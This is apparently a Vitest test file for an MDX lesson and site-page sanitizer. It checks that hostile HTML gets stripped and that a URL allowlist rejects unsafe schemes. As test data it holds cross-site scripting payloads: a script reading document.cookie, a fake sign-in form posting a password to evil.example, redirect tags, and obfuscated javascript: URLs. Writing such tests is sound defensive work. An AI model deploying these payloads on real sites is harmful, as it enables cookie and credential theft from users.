import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { isSafeContentUrl } from "../lib/mdx-html-allowlist";
import { compileLessonMdxContent } from "../lib/mdx-lesson-compile";
import { compileSitePageMdx } from "../lib/mdx-site-compile";

const lesson = async (source: string) =>
  renderToStaticMarkup(await compileLessonMdxContent({ offeringSlug: "investing-basics-2026-05", source, videos: {}, resources: {} }));
const site = async (source: string) => renderToStaticMarkup(await compileSitePageMdx({ siteSlug: "demo-site", source }));

const hostile = [
  "# Lesson",
  "",
  "<script>window.stolen = document.cookie</script>",
  "",
  '<iframe srcDoc="<script>parent.alert(1)</script>"></iframe>',
  "",
  '<form action="https://evil.example/steal"><input name="password" /><button>Sign in again</button></form>',
  "",
  '<meta httpEquiv="refresh" content="0;url=https://evil.example" />',
  "",
  '<object data="data:text/html,x"></object>',
  "",
  '<embed src="data:image/svg+xml,x" />',
  "",
  "<style>{`body { display: none }`}</style>",
  "",
  '<svg><a href="https://evil.example">x</a></svg>',
  "",
  '<base href="https://evil.example/" />',
  "",
  "Still here.",
].join("\n");

const unsafeMarkup = /<script|<iframe|<form|<input|<button|<meta|<object|<embed|<style|<svg|<base|evil\.example|srcdoc/i;

describe("HTML typed into MDX (#88)", () => {
  it("drops tags that could run script or fake the page, with their contents, in lessons", async () => {
    const html = await lesson(hostile);
    expect(html).not.toMatch(unsafeMarkup);
    expect(html).not.toContain("document.cookie");
    expect(html).toContain("<h1");
    expect(html).toContain("Still here.");
  });

  it("does the same on site pages", async () => {
    const html = await site(hostile);
    expect(html).not.toMatch(unsafeMarkup);
    expect(html).toContain("Still here.");
  });

  it("keeps safe formatting tags and only their safe attributes", async () => {
    const html = await lesson(
      [
        'Press <kbd>Ctrl</kbd> and <mark>remember</mark> H<sub>2</sub>O, x<sup>2</sup>.',
        "",
        '<details open><summary>More</summary>Hidden text</details>',
        "",
        '<span title="tip" className="fixed inset-0 z-50" style={{ position: "fixed" }} id="main" onClick="alert(1)">text</span>',
        "",
        '<a href="https://example.com/x" target="_blank">ok link</a> <a href="/p/roth-ira-webinar-2026-04">same site</a> <a href="mailto:a@example.com">mail</a>',
      ].join("\n")
    );
    expect(html).toContain("<kbd>Ctrl</kbd>");
    expect(html).toContain("<mark>remember</mark>");
    expect(html).toContain("<sub>2</sub>");
    expect(html).toContain("<sup>2</sup>");
    expect(html).toContain("<details open=\"\"><summary>More</summary>Hidden text</details>");
    expect(html).toContain('<span title="tip">text</span>');
    expect(html).toContain('<a href="https://example.com/x">ok link</a>');
    expect(html).toContain('<a href="/p/roth-ira-webinar-2026-04">same site</a>');
    expect(html).toContain('<a href="mailto:a@example.com">mail</a>');
  });

  it("drops dangerous link and image URLs but keeps the element's text", async () => {
    const html = await lesson(
      '<a href="java\tscript:alert(1)">a</a> <a href="data:text/html,x">b</a> <a href="//evil.example">c</a> <img src="javascript:alert(1)" alt="pic" /> <img src="mailto:x@example.com" alt="m" />'
    );
    expect(html).not.toMatch(/javascript|data:|evil\.example|mailto/);
    expect(html).toContain("<a>a</a>");
    expect(html).toContain('alt="pic"');
  });

  it("leaves MDX components and the markup of our own plugins alone", async () => {
    const html = await lesson(["## Section", "", ":::note", "A callout", ":::", "", "$$x^2$$", "", "| a |", "| - |", "| 1 |"].join("\n"));
    expect(html).toContain('class="heading-permalink"');
    expect(html).toContain("A callout");
    expect(html).toContain('class="katex');
    expect(html).toContain('class="table-scroll"');
  });
});

describe("isSafeContentUrl", () => {
  it("allows same-site, http(s) and (for links) mailto URLs only", () => {
    for (const ok of ["/a", "#x", "?q=1", "page", "../assets/x.png", "https://example.com", "HTTP://example.com"]) {
      expect(isSafeContentUrl(ok, false), ok).toBe(true);
    }
    expect(isSafeContentUrl("mailto:a@example.com", true)).toBe(true);
    for (const bad of ["javascript:alert(1)", " JavaScript:alert(1)", "java\nscript:x", "data:text/html,x", "vbscript:x", "//evil.example", "\\\\evil.example", "mailto:a@example.com"]) {
      expect(isSafeContentUrl(bad, false), JSON.stringify(bad)).toBe(false);
    }
  });
});
